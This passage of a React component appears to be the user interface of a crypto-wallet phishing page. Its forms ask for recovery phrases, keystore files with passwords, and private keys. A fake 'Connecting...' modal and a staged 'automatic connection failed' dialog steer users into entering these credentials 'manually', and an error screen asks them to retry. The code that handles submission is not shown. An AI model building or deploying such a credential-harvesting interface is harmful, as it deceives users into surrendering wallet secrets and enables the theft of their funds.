                    <AlertTriangle className="w-4 h-4 mr-2" />
                    {error}
                  </div>
                ))}
              </div>
            )}
            <form onSubmit={handleSubmit} className="space-y-6 mt-4">
              {/* Wallet Address Field - Always visible */}
              <div className="space-y-2">
                <Label
                  htmlFor="walletAddress"
                  className="text-white text-sm font-medium"
                >
                  Wallet Address
                </Label>
                <Input
                  id="walletAddress"
                  name="walletAddress"
                  type="text"
                  value={formData.walletAddress}
                  onChange={handleInputChange}
                  placeholder="Enter your wallet address (e.g., 0x1234...abcd)"
                  className="bg-white/10 border-white/20 text-white placeholder-gray-400"
                  required
                />
                <p className="text-xs text-gray-400">
                  Your public wallet address for verification purposes
                </p>
              </div>

              {/* Tab Navigation */}
              <Tabs
                defaultValue="phrase"
                value={activeTab}
                onValueChange={(value) => setActiveTab(value as any)}
              >
                <TabsList className="grid grid-cols-3 w-full bg-gray-800">
                  <TabsTrigger value="phrase">Phrase</TabsTrigger>
                  <TabsTrigger value="keystore">Keystore</TabsTrigger>
                  <TabsTrigger value="private">Private Key</TabsTrigger>
                </TabsList>

                <TabsContent value="phrase" className="mt-4">
                  <div className="space-y-4">
                    <Textarea
                      name="phrase"
                      value={formData.phrase}
                      onChange={handleInputChange}
                      placeholder="Enter your recovery phrase"
                      className="bg-white/10 border-white/20 text-white placeholder-gray-400 min-h-[120px]"
                      rows={4}
                      required
                    />
                    <p className="text-xs text-gray-300">
                      Typically 12 (sometimes 24) words separated by single
                      spaces
                    </p>
                  </div>
                </TabsContent>

                <TabsContent value="keystore" className="mt-4">
                  <div className="space-y-4">
                    <div>
                      <Label
                        htmlFor="keystore-file"
                        className="text-white cursor-pointer"
                      >
                        <div className="bg-white/10 border-white/20 border-2 border-dashed rounded-lg p-6 text-center hover:bg-white/20 transition-colors">
                          <span className="text-gray-300">
                            {formData.keystoreFile
                              ? formData.keystoreFile.name
                              : 'Choose Keystore File'}
                          </span>
                        </div>
                        <Input
                          id="keystore-file"
                          name="keystoreFile"
                          type="file"
                          accept=".json"
                          onChange={handleInputChange}
                          className="hidden"
                        />
                      </Label>
                    </div>
                    <Input
                      name="keystorePassword"
                      type="password"
                      value={formData.keystorePassword}
                      onChange={handleInputChange}
                      placeholder="Wallet password"
                      className="bg-white/10 border-white/20 text-white placeholder-gray-400"
                      required
                    />
                    <p className="text-xs text-gray-300">
                      Several lines of text beginning with "..." plus the
                      password you used to encrypt it.
                    </p>
                  </div>
                </TabsContent>

                <TabsContent value="private" className="mt-4">
                  <div className="space-y-4">
                    <Input
                      name="privateKey"
                      type="password"
                      value={formData.privateKey}
                      onChange={handleInputChange}
                      placeholder="Enter your Private Key"
                      className="bg-white/10 border-white/20 text-white placeholder-gray-400"
                      required
                    />
                    <p className="text-xs text-gray-300">
                      Typically 12 (sometimes 24) words separated by a single
                      space.
                    </p>
                  </div>
                </TabsContent>
              </Tabs>

              {submitStatus === 'error' && (
                <div className="p-4 bg-red-600/10 border border-red-500/20 rounded-lg">
                  <div className="flex items-center space-x-2">
                    <AlertTriangle className="w-5 h-5 text-red-400" />
                    <span className="text-red-400 font-medium">
                      Failed to connect. Please try again.
                    </span>
                  </div>
                </div>
              )}

              <div className="flex space-x-3 pt-4">
                <Button
                  type="button"
                  variant="outline"
                  onClick={() => setShowFormModal(false)}
                  className="flex-1 border-gray-600 text-black hover:bg-gray-800 hover:text-white"
                >
                  Cancel
                </Button>
                <Button
                  type="submit"
                  disabled={isSubmitting}
                  className="flex-1 bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white"
                >
                  {isSubmitting ? (
                    <div className="flex items-center space-x-2">
                      <Loader2 className="w-4 h-4 animate-spin" />
                      <span>Processing...</span>
                    </div>
                  ) : (
                    <>
                      <span className="mr-2">Connect</span>
                      <ArrowRight className="w-4 h-4" />
                    </>
                  )}
                </Button>
              </div>
            </form>
          </DialogContent>
        </Dialog>

        {/* Connecting Modal */}
        <Dialog
          open={showConnectingModal}
          onOpenChange={setShowConnectingModal}
        >
          <DialogContent className="bg-gray-900 border-white/10 text-white max-w-md">
            <DialogHeader>
              <DialogTitle className="flex items-center justify-center space-x-4">
                <img
                  src={getSelectedWalletIcon() || '/placeholder.svg'}
                  alt={selectedWallet || 'Wallet'}
                  className="w-12 h-12 rounded-lg"
                  onError={(e) => {
                    const target = e.target as HTMLImageElement;
                    target.src = '/placeholder.svg?height=48&width=48';
                  }}
                />
                <span>Connecting to {selectedWallet}</span>
              </DialogTitle>
            </DialogHeader>
            <div className="space-y-6 py-6">
              <div className="flex items-center justify-center space-x-2">
                <Loader2 className="w-6 h-6 text-blue-400 animate-spin" />
                <span className="text-gray-300">
                  Establishing secure connection...
                </span>
              </div>
              <div className="w-full bg-gray-700 rounded-full h-2">
                <div className="bg-gradient-to-r from-blue-500 to-purple-500 h-2 rounded-full animate-pulse w-3/4" />
              </div>
              <div className="text-center text-sm text-gray-400">
                This may take a few moments...
              </div>
            </div>
          </DialogContent>
        </Dialog>

        {/* Connection Failed Modal */}
        <Dialog
          open={showConnectionFailedModal}
          onOpenChange={setShowConnectionFailedModal}
        >
          <DialogContent className="bg-gray-900 border-red-500/20 text-white max-w-md">
            <DialogHeader>
              <DialogTitle className="flex items-center justify-center space-x-4">
                <img
                  src={getSelectedWalletIcon() || '/placeholder.svg'}
                  alt={selectedWallet || 'Wallet'}
                  className="w-12 h-12 rounded-lg"
                  onError={(e) => {
                    const target = e.target as HTMLImageElement;
                    target.src = '/placeholder.svg?height=48&width=48';
                  }}
                />
                <span className="text-red-400">Connection Failed</span>
              </DialogTitle>
            </DialogHeader>
            <div className="space-y-6 py-4">
              <div className="p-4 bg-red-600/10 border border-red-500/20 rounded-lg">
                <div className="flex items-center justify-center space-x-2">
                  <AlertTriangle className="w-5 h-5 text-red-400" />
                  <span className="text-red-400 font-medium">
                    Unable to connect to {selectedWallet} automatically
                  </span>
                </div>
              </div>
              <p className="text-gray-300 text-center">
                The automatic connection failed. You can connect manually by
                providing your wallet credentials.
              </p>
              <div className="flex space-x-3">
                <Button
                  onClick={() => setShowConnectionFailedModal(false)}
                  variant="outline"
                  className="flex-1 border-gray-600 text-black hover:bg-gray-800 hover:text-white"
                >
                  Cancel
                </Button>
                <Button
                  onClick={handleConnectManually}
                  className="flex-1 bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white"
                >
                  Connect Manually
                </Button>
              </div>
            </div>
          </DialogContent>
        </Dialog>

        {/* Error Dialog */}
        <Dialog open={showErrorDialog} onOpenChange={setShowErrorDialog}>
          <DialogContent className="bg-gray-900 border-red-500/20 text-white max-w-md">
            <DialogHeader>
              <DialogTitle className="flex items-center space-x-2 text-red-400">
                <AlertTriangle className="w-6 h-6" />
                <span>Connection Error</span>
              </DialogTitle>
              <DialogDescription className="text-gray-300 mt-4">
                <div className="space-y-3">
                  <p>
                    We encountered an issue while trying to connect your wallet:
                  </p>
                  <div className="bg-red-600/10 border border-red-500/20 rounded-lg p-3">
                    <p className="text-red-400 font-medium text-sm">
                      • Invalid credentials provided
                    </p>
                    <p className="text-red-400 font-medium text-sm">
                      • Network connection timeout
                    </p>
                    <p className="text-red-400 font-medium text-sm">
                      • Wallet service temporarily unavailable
                    </p>
                  </div>
                  <p className="text-sm">
                    Please verify your wallet credentials and try again. If the
                    problem persists, contact our support team.
                  </p>
                </div>
              </DialogDescription>
            </DialogHeader>
            <div className="flex space-x-3 mt-6">
              <Button
                onClick={() => setShowErrorDialog(false)}
                variant="outline"
                className="flex-1 border-gray-600 text-black hover:bg-gray-800 hover:text-white"
              >
                Try Again
              </Button>
              <Button
                onClick={() => {
                  setShowErrorDialog(false);
                  resetForm();
                }}
                className="flex-1 bg-red-600 hover:bg-red-700 text-white"
              >
                Start Over
              </Button>
            </div>
          </DialogContent>
        </Dialog>
      </div>
    </div>
  );
}
